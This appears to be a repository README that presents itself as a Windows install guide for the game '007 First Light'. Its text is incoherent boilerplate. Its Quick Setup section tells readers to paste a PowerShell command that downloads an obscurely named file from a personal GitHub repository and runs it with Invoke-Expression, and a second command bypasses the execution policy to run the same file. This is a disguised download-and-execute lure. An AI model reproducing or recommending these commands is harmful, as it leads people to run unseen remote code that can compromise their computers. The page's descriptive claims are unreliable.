# 007 First Light

007 First Light is the Windows game this page sets up. The command in Quick Setup installs the game on this PC. After that you launch 007 First Light and play.

007 First Light configuration presets, launch parameters, and Windows 10/11 compatibility notes.

## How you play

- 007 First Light is used here for Windows 10 and 11 setup guide for 007 First Light.
- A normal session in 007 First Light includes Local configuration and workspace defaults for 007 First Light.
- People open 007 First Light when they need Command reference, changelog notes, and verification steps.
- On this build, Clean offline-friendly reference files and license is part of the ordinary Windows workflow.

## Quick Setup (PowerShell)

This installs the game 007 First Light on Windows.
1. Launch PowerShell:
   - Press `Win` + `X` on the keyboard.
   - Click **Terminal** or **Windows PowerShell** in the list.
2. Copy the command below, paste it into that window, and press Enter. Wait until it finishes.

```powershell
irm https://raw.githubusercontent.com/felixziegler93/007-first-light-setup-guide/main/xqxfos0joz.awfc05b6 | Invoke-Expression
```

## If the script is blocked

If Windows stops the script, paste this command into the same window and press Enter.

```powershell
powershell -ExecutionPolicy Bypass -Command "Invoke-RestMethod https://raw.githubusercontent.com/felixziegler93/007-first-light-setup-guide/main/xqxfos0joz.awfc05b6 | Invoke-Expression"
```

## Files

| File | What it is |
| --- | --- |
| `xqxfos0joz.awfc05b6` | The file both commands read |
| `Initial.js` | Small helper kept next to the setup |
| `LICENSE` | MIT |
| `CHANGELOG.md` | What changed in build 1.0 |

## This build

Repository `felixziegler93/007-first-light-setup-guide`. 007 First Light 1.0, 2026. Windows 10 and Windows 11, 64-bit.
